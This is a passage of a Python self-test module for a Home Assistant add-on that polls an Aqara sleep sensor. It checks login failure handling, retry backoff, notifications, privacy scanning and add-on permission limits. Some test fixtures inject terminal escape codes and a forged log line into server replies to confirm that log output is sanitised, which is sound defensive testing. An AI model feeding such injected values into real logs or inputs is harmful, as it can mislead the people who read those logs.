        "msgDetails": "Invalid sign",
    }
    client = module.Aqara("USA")
    if client.login():
        fail("a 106 reply must not count as a successful sign-in")
    if (client.last_error or {}).get("msgDetails") != "Invalid sign":
        fail(f"a failed sign-in must keep Aqara's reply for the cause: {client.last_error}")
    if not any(
        level == "error" and msg.startswith("Aqara login failed") and "Invalid sign" in msg
        for level, msg in logged
    ):
        fail(f"the sign-in failure line must carry msgDetails: {logged}")
    module.Aqara._post = lambda self, path, body: {"code": 0, "result": {"token": "t", "userId": "u"}}
    if not client.login() or client.last_error is not None:
        fail("a successful sign-in must clear the last failure")
    # Every sign-in starts like the first one: the expired session's token is
    # not signed into the request that replaces it.
    tokens_sent = []
    module.Aqara._post = lambda self, path, body: tokens_sent.append(self.token) or {
        "code": 0,
        "result": {"token": "t2", "userId": "u"},
    }
    client.login()
    if tokens_sent != [None]:
        fail(f"a sign-in must not carry the previous session's token: {tokens_sent}")

    # The poll loop's warning before it signs in again, driven through main().
    module = load_poller_module("poller_detail_logged_loop")
    logged = []

    class FakeClient:
        def publish(self, *args, **kwargs):
            pass

        def loop_stop(self):
            pass

        def disconnect(self):
            pass

    # The first query ends the session; the query after the new sign-in comes
    # back unreadable, carrying the sensor's id.
    replies = [
        {"code": 108, "message": "Token has expired\x1b[31m", "msgDetails": "session replaced"},
        {"code": 0, "result": {"subjectId": "lumi1.0123456789ab"}},
    ]

    class SessionEndedAqara:
        def __init__(self, area):
            self.last_error = None

        def login(self):
            return True

        def res_query(self, did, options):
            return replies.pop(0) if replies else {"code": 0, "result": {}}

    def fake_sleep(seconds):
        module._running = False
        return False

    module.make_mqtt = lambda: FakeClient()
    module.publish_discovery = lambda client: None
    module.Aqara = SessionEndedAqara
    module.interruptible_sleep = fake_sleep
    module.log = lambda level, msg: logged.append((level, msg))
    module.notify_problem = lambda cause: True
    module.clear_problem_notification = lambda: True
    module.USER, module.PASSWORD, module.SUBJECT = "u", "p", "did"
    module._running = True
    module.main()
    if not any(
        level == "warning" and "res/query" in msg and "session replaced" in msg
        for level, msg in logged
    ):
        fail(f"the res/query warning must carry msgDetails: {logged}")
    # Server text reaches these lines as plain text, and the raw reply, which
    # can carry the sensor's id, is logged at debug level only.
    for level, msg in logged:
        if any(raw in msg for raw in ("\n", "\r", "\x1b")):
            fail(f"a log line must not carry raw server text: {msg!r}")
        if level != "debug" and "lumi1." in msg:
            fail(f"the raw Aqara reply may only be logged at debug level: [{level}] {msg}")
    if not any(level == "debug" and "lumi1." in msg for level, msg in logged):
        fail(f"the raw Aqara reply must still be logged at debug level: {logged}")


def check_problem_entity_is_independent() -> None:
    """The diagnostic entity must survive the outage it describes."""
    module = load_poller_module("poller_problem_entity")
    payload = module.problem_discovery_payload()
    json.dumps(payload)

    if "availability_topic" in payload:
        fail(
            "the problem entity must not hang off AVAIL_TOPIC: it would go "
            "unavailable at the moment its reason is needed"
        )
    if "expire_after" in payload:
        fail(
            "the problem entity must not expire; process death is covered by "
            "the MQTT will instead"
        )
    if payload.get("device_class") != "problem":
        fail("the problem entity must use device_class: problem")
    if payload.get("entity_category") != "diagnostic":
        fail("the problem entity must be entity_category: diagnostic")
    if payload.get("state_topic") == module.AVAIL_TOPIC:
        fail("the problem entity must not publish on the vitals availability topic")
    if payload.get("json_attributes_topic") != module.PROBLEM_ATTR_TOPIC:
        fail("the problem entity must expose its cause via json_attributes_topic")

    # The will is the only thing that flags an ungraceful death, since this
    # entity has no expire_after.
    wills = []

    class WillClient:
        def will_set(self, topic, payload=None, qos=0, retain=False):
            wills.append((topic, payload, retain))

        def username_pw_set(self, *args, **kwargs):
            pass

        def tls_set(self, *args, **kwargs):
            pass

        def connect(self, *args, **kwargs):
            pass

        def loop_start(self):
            pass

    # module.mqtt is the shared import stub, so restore it or every later
    # check sees this fake.
    original_client = module.mqtt.Client
    try:
        module.mqtt.Client = lambda *args, **kwargs: WillClient()
        module.make_mqtt()
    finally:
        module.mqtt.Client = original_client
    if (module.PROBLEM_STATE_TOPIC, "ON", True) not in wills:
        fail(f"MQTT will must flag a problem on ungraceful death, got {wills}")

    # A correct payload is not enough: Home Assistant only creates the entity
    # if the discovery message actually goes out.
    discovery = []

    class DiscoveryClient:
        def publish(self, topic, payload=None, qos=0, retain=False):
            discovery.append((topic, payload, retain))

    original_log = module.log
    try:
        module.log = lambda level, msg: None
        module.publish_discovery(DiscoveryClient())
    finally:
        module.log = original_log
    expected_topic = (
        f"{module.DISCOVERY_PREFIX}/binary_sensor/{module.NODE}/"
        "connection_problem/config"
    )
    published = [entry for entry in discovery if entry[0] == expected_topic]
    if not published:
        fail(
            f"publish_discovery never published the problem entity to "
            f"{expected_topic}; got {sorted({t for t, _, _ in discovery})}"
        )
    if not published[0][2]:
        fail("the problem entity's discovery message must be retained")
    if json.loads(published[0][1]).get("device_class") != "problem":
        fail("the published problem discovery payload lost its device_class")


def check_health_grace_and_notifications() -> None:
    module = load_poller_module("poller_health")

    published = []
    notifications = []

    class FakeClient:
        def publish(self, topic, payload=None, qos=0, retain=False):
            published.append((topic, payload))

    module.notify_problem = lambda cause: notifications.append(("create", cause))
    module.clear_problem_notification = lambda: notifications.append(("dismiss", None))
    module.log = lambda level, msg: None

    health = module.Health(FakeClient())

    # A single DNS blip must not raise a notification, and the flag must fire
    # on the Nth consecutive failure rather than merely "eventually".
    grace = module.TRANSIENT_FAILURE_GRACE
    for attempt in range(1, grace + 1):
        health.failed("transient", "cannot reach Aqara", -1)
        if attempt < grace and notifications:
            fail(
                f"transient failure {attempt}/{grace} raised a notification "
                "before the grace window elapsed"
            )
        if attempt == grace and not notifications:
            fail(f"the {grace}th consecutive transient failure must be flagged")
    raised = len(notifications)
    published_during_outage = len(published)
    health.failed("transient", "cannot reach Aqara", -1)
    if len(notifications) != raised:
        fail("an ongoing problem must not re-notify every poll interval")
    # Same reasoning as the healthy path: the payload is retained and nothing
    # in it changed, so republishing writes a Recorder row per poll for the
    # entire outage.
    if len(published) != published_during_outage:
        fail(
            "an unchanged ongoing problem must not republish the retained "
            f"payload; got {published[published_during_outage:]}"
        )

    # A blip that turns out to be a permanent rejection must update the text,
    # on the surface the user actually reads: "wait, it clears on its own" and
    # "update SleepRadar" call for different actions.
    health.failed(
        "permanent",
        "Aqara's USA server rejected SleepRadar's request. Technical details: "
        "Aqara code 106",
        106,
    )
    if len(notifications) == raised:
        fail("a changed cause must update the notification, not keep the old text")
    if "106" not in (notifications[-1][1] or ""):
        fail(f"the updated notification must carry the new cause: {notifications[-1]}")

    health.recovered()
    if notifications[-1][0] != "dismiss":
        fail("recovery must dismiss the notification it raised")
    if (module.PROBLEM_STATE_TOPIC, "OFF") not in published:
        fail("recovery must publish OFF to the problem topic")

    # Steady-state healthy polls must be silent. The attributes carry a
    # last_successful_poll timestamp, so republishing them every interval
    # writes a retained update per poll, 1440 a day, to an entity this repo
    # recommends for Recorder.
    published.clear()
    notifications.clear()
    for _ in range(5):
        health.recovered()
    if published:
        fail(
            "an already-healthy poll must not republish the problem topic; "
            f"got {published}"
        )
    if notifications:
        fail(f"an already-healthy poll must not touch notifications: {notifications}")

    # A rejected credential is flagged immediately: retrying cannot fix it.
    fresh = module.Health(FakeClient())
    notifications.clear()
    logged = []
    module.log = lambda level, msg: logged.append((level, msg))
    cause = "Aqara didn't accept SleepRadar's sign-in."
    fresh.failed("permanent", cause, 810)
    if not notifications:
        fail("a permanent failure must be flagged on the first occurrence")
    # README promises the log carries the same message at error level.
    if not any(level == "error" and msg.endswith(cause) for level, msg in logged):
        fail(f"a flagged problem must be logged at error level with its cause: {logged}")


def check_auth_backoff_schedule() -> None:
    """The gap between sign-in attempts must match AUTH_RETRY_BACKOFF.

    The poll loop sleeps one INTERVAL at the end of every iteration, so a
    naive `auth_wait = auth_delay` produces a real gap of auth_delay+INTERVAL
    and a countdown log that understates the wait.
    """
    module = load_poller_module("poller_backoff")
    interval = module.INTERVAL

    # Drive the real main() loop. Reimplementing the schedule here would pin
    # the intention while leaving the loop free to drift away from it.
    clock = {"t": 0}
    attempts = []

    class FakeClient:
        def publish(self, *args, **kwargs):
            pass

        def loop_stop(self):
            pass

        def disconnect(self):
            pass

    class RejectingAqara:
        def __init__(self, area):
            self.last_error = None

        def login(self):
            attempts.append(clock["t"])
            self.last_error = {"code": 106, "message": "Request failed."}
            return False

        def res_query(self, did, options):
            return {"code": 106, "message": "Request failed."}

    def fake_sleep(seconds):
        clock["t"] += seconds
        if clock["t"] > 20000:
            module._running = False
        return module._running

    module.make_mqtt = lambda: FakeClient()
    module.publish_discovery = lambda client: None
    module.Aqara = RejectingAqara
    module.interruptible_sleep = fake_sleep
    module.log = lambda level, msg: None
    module.notify_problem = lambda cause: True
    module.clear_problem_notification = lambda: True
    module.USER, module.PASSWORD, module.SUBJECT = "u", "p", "did"
    module._running = True
    module.main()

    if len(attempts) < 5:
        fail(f"expected several sign-in attempts to measure, got {len(attempts)}")
    # Drop the startup login: it precedes the loop and has no backoff.
    gaps = [b - a for a, b in zip(attempts[1:], attempts[2:])]
    expected, delay = [], module.AUTH_RETRY_BACKOFF
    while len(expected) < len(gaps):
        expected.append(max(delay, interval))
        delay = min(delay * 2, module.AUTH_RETRY_BACKOFF_MAX)
    if gaps != expected:
        fail(f"auth backoff gaps {gaps[:6]} do not match the schedule {expected[:6]}")
    if max(gaps) > module.AUTH_RETRY_BACKOFF_MAX:
        fail(f"auth backoff exceeded its cap: {max(gaps)}s")


def check_notification_failure_is_soft() -> None:
    """Losing a notification must never take the poller down."""
    module = load_poller_module("poller_notify_soft")
    module.SUPERVISOR_TOKEN = "test-token"
    module.log = lambda level, msg: None

    def boom(*args, **kwargs):
        raise OSError("supervisor proxy refused the call")

    # urllib is the real stdlib module, shared by every later check.
    original_urlopen = module.urllib.request.urlopen
    try:
        module.urllib.request.urlopen = boom
        if (
            module.call_core_service("persistent_notification", "create", {})
            is not False
        ):
            fail("a refused core API call must report failure, not success")
    finally:
        module.urllib.request.urlopen = original_urlopen

    module.SUPERVISOR_TOKEN = ""
    if module.call_core_service("persistent_notification", "create", {}) is not False:
        fail("call_core_service must no-op without a Supervisor token")

    # An undelivered notification is itself an outage the user cannot see, so
    # it belongs at warning rather than swallowed at debug.
    logged = []
    module.log = lambda level, msg: logged.append((level, msg))
    module.call_core_service = lambda domain, service, payload: False
    if module.notify_problem("Aqara didn't accept SleepRadar's sign-in.") is not False:
        fail("notify_problem must report an undelivered notification")
    warnings = [msg for level, msg in logged if level == "warning"]
    if not warnings:
        fail(
            "a notification that could not be delivered must log at warning, "
            f"got {logged}"
        )
    if not any("Configuration" in msg for msg in warnings):
        fail(f"the warning must name the re-approval step: {warnings}")


def check_addon_permissions(config=None) -> None:
    """Pin the add-on's permission surface.

    This add-on holds Aqara cloud credentials. Every one of these keys widens
    what a compromise reaches, so changing one has to be an edit here and not
    only a flip in config.yaml.
    """
    if config is None:
        config = yaml.safe_load((ROOT / "aqara_fp2_sleep/config.yaml").read_text())
    expected = {
        # Granted: raises and dismisses the persistent notification naming why
        # the Aqara connection is down. Nothing else uses it.
        "homeassistant_api": True,
        "hassio_api": False,
    }
    for key, want in expected.items():
        got = config.get(key, False)
        if got != want:
            fail(
                f"add-on permission {key} is {got!r}, expected {want!r}. "
                "A permission change needs a matching update to "
                "check_addon_permissions in the same commit."
            )
    for key in ("host_network", "host_pid", "privileged", "full_access", "auth_api"):
        if config.get(key):
            fail(f"add-on must not request {key}")


def run_self_test() -> None:
    failures = []

    def expect_pass(name, fn):
        try:
            fn()
        except Exception as exc:  # noqa: BLE001 - reports any unexpected failure
            failures.append(f"{name}: unexpected {type(exc).__name__}: {exc}")

    def expect_fail(name, fn):
        try:
            fn()
        except ValidationError:
            return
        except Exception as exc:  # noqa: BLE001
            failures.append(
                f"{name}: raised {type(exc).__name__} instead of ValidationError ({exc})"
            )
            return
        failures.append(f"{name}: expected ValidationError, none raised")

    def expect_fail_matching(name, fn, needle):
        """Require a ValidationError whose message contains `needle`.

        expect_fail() only type-checks, so a fixture that trips a *different*
        guard than the one under test still passes. Use this where several
        guards reject the same input and only one of them is being pinned.
        """

        try:
            fn()
        except ValidationError as exc:
            if needle not in str(exc):
                failures.append(
                    f"{name}: raised ValidationError without {needle!r} ({exc})"
                )
            return
        except Exception as exc:  # noqa: BLE001
            failures.append(
                f"{name}: raised {type(exc).__name__} instead of ValidationError ({exc})"
            )
            return
        failures.append(f"{name}: expected ValidationError, none raised")

    def build_fixture(name, fn):
        """Build a mutation fixture without aborting the whole self-test.

        These builders parse the real ci.yml and settings.toml. Calling them
        bare let a ValidationError escape run_self_test() entirely, discarding
        every failure collected so far — exactly when several are most likely.
        """

        try:
            return fn()
        except ValidationError as exc:
            failures.append(f"{name}: fixture unavailable, mutations skipped ({exc})")
            return None

    card = (ROOT / "card/sleepradar-card.js").read_text()
    readme = (ROOT / "README.md").read_text()
    tracking = (ROOT / "examples/sleep_tracking.yaml").read_text()
    dashboard = (ROOT / "examples/dashboard-sleep.yaml").read_text()
    automations = (ROOT / "examples/automations.yaml").read_text()
    examples_readme = (ROOT / "examples/README.md").read_text()
    recorder = (ROOT / "examples/recorder.yaml").read_text()
    ghost_vitals_fixture = (ROOT / GHOST_VITALS_FIXTURE).read_text()
    run_script = (ROOT / "aqara_fp2_sleep/run.sh").read_text()
    conductor_settings = (ROOT / ".conductor/settings.toml").read_text()
    addon_config = yaml.safe_load((ROOT / "aqara_fp2_sleep/config.yaml").read_text())
    favicon_source = (ROOT / FAVICON_SOURCE).read_bytes()
    favicon = (ROOT / FAVICON_PATH).read_bytes()
    dashboard_preview_fixture = (ROOT / DASHBOARD_PREVIEW_FIXTURE).read_text()
    dashboard_preview_svg = (ROOT / DASHBOARD_PREVIEW_SVG).read_text()
    entity_ids = {f"sensor.{oid}" for oid in EXPECTED_OBJECT_IDS}
    diagnostic_entity_id = "binary_sensor.aqara_fp2_sleep_connection_problem"
    published_paths = [
        "assets/feature-gifs/example.gif",
        "assets/feature-gifs/example.mp4",
        "videos/example/index.html",
    ]

    expect_pass("favicon real", lambda: check_favicon(favicon_source, favicon))
    managed_manifest = (ROOT / ".config/commit-lint/MANIFEST.json").read_text()
    expect_pass("managed-file digests", lambda: check_managed_file_manifest(managed_manifest))
    stale_manifest = json.loads(managed_manifest)
    first_managed_file = next(iter(stale_manifest["files"]))
    stale_manifest["files"][first_managed_file] = "0" * 64
    expect_fail_matching(
        "managed-file digest drift",
        lambda: check_managed_file_manifest(json.dumps(stale_manifest)),
        "digest differs",
    )
    expect_fail_matching(
        "managed-file path escape",
        lambda: check_managed_file_manifest(json.dumps({"files": {"../fixture": "0" * 64}})),
        "invalid path or digest",
    )
    expect_pass(
        "dashboard preview constructed source",
        lambda: check_dashboard_preview(dashboard_preview_fixture, dashboard_preview_svg),
    )
    expect_fail(
        "dashboard preview SVG drift",
        lambda: check_dashboard_preview(
            dashboard_preview_fixture,
            dashboard_preview_svg.replace("LAST NIGHT", "SENSOR HISTORY", 1),
        ),
    )
    for label, old, new in [
        ("unsupported stage", '"stage": "Light"', '"stage": "Awake"'),
        ("fixture drift", '"average": 62', '"average": 63'),
        ("origin", "constructed illustration; no recorded telemetry", "recorded telemetry"),
    ]:
        expect_fail(
            f"dashboard preview {label}",
            lambda old=old, new=new: check_dashboard_preview(
                dashboard_preview_fixture.replace(old, new, 1), dashboard_preview_svg
            ),
        )
    expect_pass("addon config real", lambda: validate_addon_config(addon_config))
    expect_pass(
        "addon config URL watchdog",
        lambda: validate_addon_config(
            dict(addon_config, watchdog="http://[HOST]:[PORT:8080]/health")
        ),
    )
    expect_pass("run script real", lambda: validate_run_script(run_script))
    expect_pass(
        "conductor settings real",
        lambda: validate_conductor_settings(conductor_settings),
    )
    expect_pass("card real", lambda: check_card_phase_semantics(card))
    expect_pass("readme real", lambda: check_readme_phase_table(readme))
    expect_pass("sleep_tracking real", lambda: check_sleep_tracking_maps(tracking))
    expect_pass("dashboard real", lambda: check_dashboard_maps(dashboard))
    expect_pass("automations real", lambda: check_automation_gates(automations))
    expect_pass(
        "examples readme real",
        lambda: check_examples_readme_gate_contract(examples_readme),
    )
    expect_pass(
        "recorder real",
        lambda: check_recorder_entities(recorder, entity_ids, diagnostic_entity_id),
    )
    expect_pass(
        "ghost-vitals synthetic fixture",
        lambda: check_ghost_vitals_evidence(ghost_vitals_fixture, readme),
    )
    expect_pass(
        "tracked published pair",
        lambda: validate_tracked_paths(published_paths),
    )
    expect_pass(
        "shared tool configuration stays eligible",
        lambda: validate_tracked_paths([
            ".config/commit-rules.json", ".conductor/settings.toml",
            ".impeccable/config.json",
        ]),
    )
    for local_path in (".conductor/settings.local.toml", ".impeccable/hook.cache.json"):
        expect_fail_matching(
            f"tracked local tool state: {local_path}",
            lambda path=local_path: validate_tracked_paths([path]),
            "local tool state must not be tracked",
        )
    expect_pass(
        "privacy scan covers authored markup",
        lambda: (
            None
            if {".html", ".svg"} <= TEXT_SUFFIXES
            else fail("TEXT_SUFFIXES must include .html and .svg")
        ),
    )
    expect_pass(
        "private inventory scan includes validator source",
        lambda: (
            None
            if Path(__file__).resolve() in iter_text_files()
            else fail("private inventory scan excluded the validator itself")
        ),
    )
    expect_fail(
        "private occupancy entity",
        lambda: check_private_strings_in_text(
            "example.md", "entity: sensor.fixture_bedroom_occupancy_probe"
        ),
    )
    expect_pass(
        "public automation placeholders pass privacy scan",
        lambda: check_private_strings_in_text("examples/automations.yaml", automations),
    )
    expect_pass(
        "neutral occupancy entity",
        lambda: check_private_strings_in_text(
            "example.md", f"entity: {OCCUPANCY_ENTITY}"
        ),
    )
    synthetic_private_terms = parse_private_terms('["fixture-site.invalid"]')
    for label, text in [
        ("literal", "https://fixture-site.invalid/api"),
        ("case variant", "https://FIXTURE-SITE.INVALID/api"),
        ("regex escaped", r"fixture\-site\.invalid"),
        ("JSON serialized regex", json.dumps(r"fixture\-site\.invalid")),
    ]:
        expect_pass(
            f"private inventory detects {label}",
            lambda text=text: (
                None
                if "private inventory term" in private_string_matches(
                    "fixture.py", text, synthetic_private_terms,
                    include_generic=False,
                )
                else fail("synthetic private inventory term was missed")
            ),
        )
    expect_pass(
        "private inventory treats terms literally",
        lambda: (
            None
            if not private_string_matches(
                "fixture.py", "fixture-siteXinvalid", synthetic_private_terms,
                include_generic=False,
            )
            else fail("private inventory interpreted a literal as a regex")
        ),
    )
    for invalid_terms in ("not JSON", "[]", "{}", '[""]', '[" "]', '[1]'):
        expect_fail(
            "private inventory rejects malformed or empty input",
            lambda invalid_terms=invalid_terms: parse_private_terms(invalid_terms),
        )
    expect_fail(
        "private inventory cannot live in publication checkout",
        lambda: load_private_terms_file(ROOT / "fixture-private-terms.json"),
    )
    for label, text in [
        ("device id", "lumi1.000000000001"),
        ("email", "fixture@example.invalid"),
        ("context path", ".context/fixture.md"),
        ("mounted config", "/mnt/fixture/config/configuration.yaml"),
        ("token path", "/home/fixture/.homeassistant_token"),
        ("bed entity", "binary_sensor.fixture_bedroom_bed_contact"),
        ("occupancy entity", "sensor.fixture_bedroom_occupancy_probe"),
        ("presence entity", "binary_sensor.fixture_bedroom_presence"),
        ("sleep entity", "sensor.fixture_bedroom_sleep_stage"),
    ]:
        expect_fail(
            f"generic privacy guard still rejects {label}",
            lambda text=text: check_private_strings_in_text("fixture.md", text),
        )
    expect_pass(
        "login failure retry loop",
        check_login_failure_falls_through_to_retry_loop,
    )
    expect_pass("failure classification", check_failure_classification)
    expect_pass("problem entity independence", check_problem_entity_is_independent)
    expect_pass("health grace and notifications", check_health_grace_and_notifications)
    expect_pass("auth backoff schedule", check_auth_backoff_schedule)
    expect_pass("notification fails soft", check_notification_failure_is_soft)
    expect_pass("notification frame", check_notification_frame)
    expect_pass("aqara detail logged", check_aqara_detail_logged)
    expect_pass("message order", check_message_order)
    expect_fail_matching(
        "message order: code before the technical details",
        lambda: check_message_order(
            lambda res, login_ok, area=None: (
                "permanent",
                "Aqara code 106 said no. What to do: update SleepRadar. Technical details: Invalid sign.",
            )
        ),
        "before its technical details",
    )
    expect_fail_matching(
        "message order: no parts",
        lambda: check_message_order(
            lambda res, login_ok, area=None: ("permanent", "Something went wrong.")
        ),
        "What to do",
    )
    def good_message(res, login_ok, area=None):
        code = res.get("code")
        technical = f"code {code}" if isinstance(code, int) else "no code"
        return "permanent", f"Aqara said no today. What to do: try again later. Technical details: {technical}."

    def broken_when(condition, damage):
        def describe(res, login_ok, area=None):
            kind, cause = good_message(res, login_ok, area)
            return kind, damage(cause) if condition(res, login_ok) else cause

        return describe

    expect_pass("message order: a well-formed fake", lambda: check_message_order(good_message))
    for label, describe, expected in (
        ("message order: None in the message", broken_when(lambda res, ok: True, lambda c: c[:-1] + " None."), "malformed"),
        ("message order: doubled period", broken_when(lambda res, ok: True, lambda c: c + "."), "malformed"),
        ("message order: no final period", broken_when(lambda res, ok: True, lambda c: c[:-1]), "malformed"),
        ("message order: broken only when signed in", broken_when(lambda res, ok: ok, lambda c: c[:-1]), "malformed"),
        ("message order: broken only with msgDetails", broken_when(lambda res, ok: "msgDetails" in res, lambda c: c[:-1]), "malformed"),
        ("message order: broken only for code 700", broken_when(lambda res, ok: res.get("code") == 700, lambda c: c[:-1]), "malformed"),
        ("message order: empty opening", broken_when(lambda res, ok: True, lambda c: " " + c[c.index("What to do:"):]), "in words"),
        (
            "message order: raw server text",
            broken_when(lambda res, ok: True, lambda c: c[:-1] + " x\n[error] fake."),
            "raw server text",
        ),
        (
            "message order: its own short code before the technical details",
            broken_when(
                lambda res, ok: isinstance(res.get("code"), int),
                lambda c: c.replace("Aqara said no today.", "Aqara said no, error " + c.rsplit("code ", 1)[-1][:-1] + "."),
            ),
            "names a number",
        ),
        ("message order: a one-word todo", broken_when(lambda res, ok: True, lambda c: c.replace("try again later.", "wait.")), "in words"),
        (
            "message order: a 106 sent to the options",
            broken_when(
                lambda res, ok: res.get("code") == 106,
                lambda c: c.replace("try again later.", "check aqara_password, then restart."),
            ),
            "options cannot fix",
        ),
    ):
        expect_fail_matching(label, lambda describe=describe: check_message_order(describe), expected)
    readme_text = build_fixture("README", lambda: (ROOT / "README.md").read_text(encoding="utf-8"))
    if readme_text is not None:
        expect_pass("README login messages", lambda: check_readme_login_messages(readme_text))
        # Built from whatever the README quotes today, so rewording a message
        # and its entry together keeps these cases meaningful.
        quotes = re.findall(r'\*\*"(.+?)"\*\*', readme_text.split("\n### Login Fails\n", 1)[-1], re.DOTALL)
        if quotes:
            first = f'**"{quotes[0]}"**'
            expect_fail_matching(
                "README login messages: an entry quotes a message the app does not send",
                lambda: check_readme_login_messages(readme_text.replace(first, '**"Aqara refused the sign-in."**', 1)),
                "does not send",
            )
            expect_fail_matching(
                "README login messages: a message without an entry",
                lambda: check_readme_login_messages(readme_text.replace(first, "A blip.", 1)),
                "no entry",
            )
            expect_fail_matching(
                "README login messages: an entry hidden in a comment",
                lambda: check_readme_login_messages(readme_text.replace(first, f"<!-- {first} -->", 1)),
                "no entry",
            )
            expect_fail_matching(
                "README login messages: a fragment that covers several messages",
                lambda: check_readme_login_messages(
                    readme_text.replace(first, f'{first}\n\n**"{quotes[0].split()[0]}"**', 1)
                ),
                "does not send",
            )
        expect_fail_matching(
            "README login messages: the section heading renamed",
            lambda: check_readme_login_messages(readme_text.replace("### Login Fails", "### Sign-in problems")),
            "Login Fails",
        )
    expect_fail_matching(
        "message order: technical details before what to do",
        lambda: check_message_order(
            lambda res, login_ok, area=None: (
                "permanent",
                f"Aqara said no today. Technical details: code {res.get('code')}. What to do: update SleepRadar.",
            )
        ),
        "then say what to do",
    )
    expect_fail_matching(
        "message order: a number in another spelling before the technical details",
        lambda: check_message_order(
            lambda res, login_ok, area=None: (
                "permanent",
                f"Error 106: Aqara said no today. What to do: update SleepRadar. Technical details: code {res.get('code')}.",
            )
        ),
        "names a number",
    )
    expect_fail_matching(
        "message order: technical details without the code",
        lambda: check_message_order(
            lambda res, login_ok, area=None: (
                "permanent",
                "Aqara said no today. What to do: update SleepRadar. Technical details: Invalid sign.",
            )
        ),
        "must carry the code",
    )
    expect_pass("area signing pairs", check_area_signing_pairs)
    poller_areas = build_fixture(
        "poller AREAS",
        lambda: copy.deepcopy(load_poller_module("poller_area_fixture").AREAS),
    )
    if poller_areas is not None:

        def changed_areas(change):
            table = copy.deepcopy(poller_areas)
            change(table)
            return table

        def pair_usa_with_eu_value(table):
            table["USA"] = dict(table["USA"], appkey=table["EU"]["appkey"])

        def all_9454_rows_on_eu_value(table):
            for area in ("CN", "RU", "KR", "USA"):
                table[area] = dict(table[area], appkey=table["EU"]["appkey"])

        def change_eu_value(table):
            table["EU"] = dict(table["EU"], appkey=table["KR"]["appkey"])

        def break_kr_row(table):
            table["KR"] = {"server": "https://example.invalid"}

        def point_usa_at_eu_host(table):
            table["USA"] = dict(table["USA"], server=table["EU"]["server"])

        def drop_ru(table):
            table.pop(sorted(table)[-1])

        def add_unpinned_region(table):
            table["ZZ-UNPINNED"] = dict(next(iter(table.values())))

        expect_fail_matching(
            "area pairs: USA pointed at another host",
            lambda: check_area_signing_pairs(changed_areas(point_usa_at_eu_host)),
            "AREAS['USA'] changed",
        )
        expect_fail_matching(
            "area pairs: region dropped",
            lambda: check_area_signing_pairs(changed_areas(drop_ru)),
            "lost region",
        )
        expect_fail_matching(
            "area pairs: region added without a pinned fingerprint",
            lambda: check_area_signing_pairs(changed_areas(add_unpinned_region)),
            "no pinned fingerprint",
        )

        expect_fail_matching(
            "area pairs: USA re-paired with EU's value",
            lambda: check_area_signing_pairs(changed_areas(pair_usa_with_eu_value)),
            "AREAS['USA'] changed",
        )
        expect_fail_matching(
            "area pairs: all four 9454 rows on one wrong value",
            lambda: check_area_signing_pairs(changed_areas(all_9454_rows_on_eu_value)),
            "changed",
        )
        expect_fail_matching(
            "area pairs: EU value changed",
            lambda: check_area_signing_pairs(changed_areas(change_eu_value)),
            "AREAS['EU'] changed",
        )
        expect_fail_matching(
            "area pairs: malformed row",
            lambda: check_area_signing_pairs(changed_areas(break_kr_row)),
            "malformed",
        )
    # The exemption in check_automation_gates was the one guard with no
    # negative fixture, and it was too broad: it keyed off the default node id,
    # so a custom mqtt_node_id smuggled an ungated sleep automation past it.
    expect_fail_matching(
        "diagnostic exemption does not cover sleep data on a custom node id",
        lambda: check_automation_gates(
            yaml.safe_dump(
                [
                    {
                        "alias": "ungated",
                        "trigger": [
                            {
                                "platform": "state",
                                "entity_id": "binary_sensor.bedroom_fp2_connection_problem",
                                "to": "on",
                            }
                        ],
                        "condition": [
                            {
                                "condition": "state",
                                "entity_id": "sensor.bedroom_fp2_sleep_state",
                                "state": "3",
                            }
                        ],
                        "action": [{"service": "light.turn_on"}],
                    }
                ]
            )
        ),
        "occupancy-gated helper",
    )
    expect_pass("addon permissions real", lambda: check_addon_permissions(addon_config))
    expect_fail_matching(
        "addon permission flipped without updating the guard",
        lambda: check_addon_permissions({**addon_config, "hassio_api": True}),
        "hassio_api",
    )
    expect_fail_matching(
        "addon requesting host network",
        lambda: check_addon_permissions({**addon_config, "host_network": True}),
        "host_network",
    )

    def mutate(text, old, new):
        if old not in text:
            failures.append(f"self-test anchor not found: {old!r}")
        return text.replace(old, new)

    def dashboard_with_duplicate_now_section():
        data = copy.deepcopy(yaml.safe_load(dashboard))
        sections = data[0]["sections"]
        now_section = next(
            section
            for section in sections
            if any(
                isinstance(card, dict) and card.get("heading") == "Now"
                for card in section.get("cards") or []
            )
        )
        sections.append(copy.deepcopy(now_section))
        return yaml.safe_dump(data, sort_keys=False)

    def dashboard_with_duplicate_live_card():
        data = copy.deepcopy(yaml.safe_load(dashboard))
        sections = data[0]["sections"]
        now_section = next(
            section
            for section in sections
            if any(
                isinstance(card, dict) and card.get("heading") == "Now"
                for card in section.get("cards") or []
            )
        )
        live_card = next(
            card
            for card in now_section["cards"]
            if isinstance(card, dict) and card.get("type") == "custom:sleepradar-card"
        )
        now_section["cards"].append(copy.deepcopy(live_card))
        return yaml.safe_dump(data, sort_keys=False)
    def conductor_command_fixtures(conductor_command):
        structured_conductor_settings = (
            "[scripts]\n"
            'setup = "true"\n'
            "[scripts.run.validate]\n"
            f"command = {json.dumps(conductor_command)}\n"
        )
        expect_pass(
            "structured conductor settings",
            lambda: validate_conductor_settings(structured_conductor_settings),
        )
        # Flat form: [scripts.run] command = "..." (no per-name sub-table). Only
        # the structured [scripts.run.<name>] form was previously covered.
        flat_conductor_settings = (
            "[scripts]\n"
            'setup = "true"\n'
            "[scripts.run]\n"
            f"command = {json.dumps(conductor_command)}\n"
        )
        expect_pass(
            "flat conductor settings",
            lambda: validate_conductor_settings(flat_conductor_settings),
        )
        expect_fail(
            "multiple conductor run commands",
            lambda: validate_conductor_settings(
                structured_conductor_settings
                + "\n[scripts.run.decoy]\n"
                + 'command = "exit 0"\n'
            ),
        )
        # Unrecognized shapes were silently skipped, so an extra runnable entry
        # could sit beside the validated one while the count still read 1.
        expect_fail(
            "conductor extra run entry with non-string command",
            lambda: validate_conductor_settings(
                structured_conductor_settings
                + "\n[scripts.run.decoy]\n"
                + 'command = ["bash", "-c", "exit 0"]\n'
            ),
        )
        # The flat form's own `command` key must fail closed too: skipping a
        # non-string value left the count at 1 (the named entry below), so the
        # list form Conductor would actually run went entirely unvalidated.
        expect_fail(
            "conductor flat non-string command beside a valid entry",
            lambda: validate_conductor_settings(
                "[scripts]\n"
                'setup = "true"\n'
                "[scripts.run]\n"
                'command = ["bash", "-c", "exit 0"]\n'
                "[scripts.run.validate]\n"
                f"command = {json.dumps(conductor_command)}\n"
            ),
        )
        expect_fail(
            "conductor flat form with stray sibling key",
            lambda: validate_conductor_settings(
                flat_conductor_settings + 'decoy = "exit 0"\n'
            ),
        )
